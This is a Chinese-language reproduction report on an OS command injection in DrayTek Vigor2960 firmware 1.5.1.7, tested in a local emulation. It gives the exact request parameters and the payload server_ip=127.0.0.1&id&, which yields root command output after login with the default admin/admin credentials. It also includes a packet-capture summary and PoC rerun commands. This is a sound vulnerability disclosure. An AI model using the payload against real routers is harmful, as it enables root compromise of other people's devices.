# VULN-ldap-search-dn-cmdinj —— DrayTek Vigor2960 1.5.1.7 `ldap_search_dn` 参数 `server_ip` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=ldap_search_dn` 处理（file offset 0x1f0f8 / vaddr 0x270f8）。读 `server_ip`、`port`、`use_ssl`、`dn`、`r_dn`、`r_pwd`，经共享清洗函数 0xad38 后拼进 `'/etc/ldap_search_dn.sh' '%s' '%s' '%s' '%s' '%s' '%s' &`（模板 vaddr 0x38d10）并 `system()`
- 触发机理：0xad38 把 `; % \` | > 空格 ' " $ TAB LF CR` 换成 `+`，只把连续 `&&` 整体替换，**单个 `&` 原样保留**；`/etc/ldap_search_dn.sh` 里 `IP_PORT="-h ${server_ip} -p ${port}"` 未加引号，且 `eval $cmd` 重新解析，`server_ip=127.0.0.1&id&` 让 `eval` 把 `id` 当作独立命令执行，命令 stdout 由 CGI 继承、直接出现在 HTTP 响应正文里
- 可观察现象（对照 → 触发）：
  - 对照：`server_ip=127.0.0.1` → HTTP 200，正文 `--------\nCan't contact LDAP server`（脚本自身文本）
  - 触发：`server_ip=127.0.0.1&id&` → HTTP 200，正文多出 `uid=0(root) gid=0(root)`（注入命令在 CGI 进程里以 root 执行）
  - 上下文：同一 payload 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, ...}}`（认证门生效，未执行）
  - 对照 2：`server_ip=127.0.0.1&nosuchcmd&` → HTTP 200，只有脚本文本，无 `uid=` 输出
- 证据（本目录）：
  - `evidence/VULN-ldap-search-dn-cmdinj.pcap` —— 93 帧真实 dumpcap 抓包（sha256 `585bbb626768c714078c72f54b7cf5e6d4ef0d731742819a1ddc4679f792e54e`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ldap-search-dn-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（固件出厂默认口令 `admin/admin`，仅在本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- 注入点只用到 `server_ip`；`port` 在脚本里与 `server_ip` 拼进同一个未引号 `IP_PORT`，静态上同样可注入，本次未动态验证（hunt 报告已注明）
- 目标容器内没有 LDAP 服务：`ldapsearch` 连接失败是正常路径（脚本仍会 `eval`），不影响 `&` 注入成立
- 命令输出直接回显在 HTTP 响应里；PoC 只跑 `id`（以及 `nosuchcmd` 对照），未做后续利用
- 明确规定不覆盖：真机；`dn`/`r_dn`/`r_pwd`（在 eval 字符串内带双引号，hunt 与本次均未验证出注入）；`use_ssl=enable` 的 ldaps 分支

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-ldap-search-dn-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-ldap-search-dn-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-ldap-search-dn-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ldap-search-dn-cmdinj.pcap`，93 帧，14068 字节，sha256 `585bbb626768c714078c72f54b7cf5e6d4ef0d731742819a1ddc4679f792e54e`
- 本次运行 nonce：`RV-866f8e5e1e10ae6cb575fe31`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T03:45:03Z`，stopped_at=`2026-12-22T03:45:06Z`，tag=`rv-VULN-ldap-search-dn-cmdinj-1797911103-2333822`
- 复核：`capinfos evidence/VULN-ldap-search-dn-cmdinj.pcap`；`grep -a 'RV-866f8e5e1e10ae6cb575fe31' evidence/VULN-ldap-search-dn-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，共 6 个 POST / 6 个响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（`formusername`/`formpassword` 为 `admin/admin` 的 base64） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 34 | `action=ldap_search_dn&server_ip=127.0.0.1&port=389&use_ssl=disable&dn=dc%3Dx&r_dn=null&r_pwd=null`（对照） | 44 | 200，`--------\nCan't contact LDAP server` |
| 54 | 同参但 `server_ip=127.0.0.1%26id%26`，**无**会话（上下文） | 60 | 200，`{"response": {"status": -10, ...}}` |
| 70 | 同参 `server_ip=127.0.0.1%26id%26`，带会话（触发） | 80 | 200，`--------\nuid=0(root) gid=0(root)\nCan't contact LDAP server` |
| 90 | `server_ip=127.0.0.1%26nosuchcmd%26`，带会话（对照 2） | 92 | 200，`--------\nCan't contact LDAP server` |

### 5.2 关键响应 / 日志

- 对照（`server_ip=127.0.0.1`）：HTTP 200，正文 `"--------\nCan't contact LDAP server"`
- 触发（`server_ip=127.0.0.1&id&`，带会话）：HTTP 200，正文 `"--------\nuid=0(root) gid=0(root)\nCan't contact LDAP server"` —— `uid=0(root) gid=0(root)` 是 `id` 的输出，脚本自身不会产生
- 无会话上下文：HTTP 200，正文 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}` —— 认证门在注入前拒绝
- 对照 2（`server_ip=127.0.0.1&nosuchcmd&`）：HTTP 200，正文 `"--------\nCan't contact LDAP server"` —— `&` 被 shell 当作分隔符执行了 `nosuchcmd`（命令不存在），但没有命令输出
- 差异只在 `server_ip` 的注入串上，`id` 输出只出现在带会话的触发请求里
- PoC 每次请求都带 `X-Repro-Nonce: RV-866f8e5e1e10ae6cb575fe31`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | HTTP 200 body `admin`，带 `SESSION_ID_VIGOR` |
| 对照 | `server_ip=127.0.0.1` | 只有脚本文本，无命令输出 | 200，`--------\nCan't contact LDAP server` |
| 上下文 | 触发 payload 无 Cookie | 认证拒绝，无命令输出 | 200，`status: -10` |
| 触发 | `server_ip=127.0.0.1&id&` | 执行 `id` 并回显 root | 200，正文含 `uid=0(root) gid=0(root)` |
| 对照 2 | `server_ip=127.0.0.1&nosuchcmd&` | `&` 生效但无命令输出 | 200，无 `uid=` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- 只动态验证了 `server_ip`；`port` 静态同理但未动态测试；`dn`/`r_dn`/`r_pwd` 未发现可利用点
- 注入只执行 `id` 回显，未做持久化、提权后利用或改配置
- `evidence/VULN-ldap-search-dn-cmdinj.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据）
- hunt 阶段证据（sealed JSON，无 PCAP）在 `../draytek_vigor2960_1.5.1.7_build/work/` 之外的归档工作区 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-ldap-search-dn-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x270f8（file offset 0x1f0f8）、清洗函数 0xad38、命令模板 vaddr 0x38d10、参数表 vaddr 0x1f1f0..0x1f208、权限门 0x1e0d4；rootfs 脚本 `/etc/ldap_search_dn.sh`
- 相关 prior art（不同产品）：CVE-2024-51304（DrayTek Vigor3900 1.5.1.3 同名函数）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
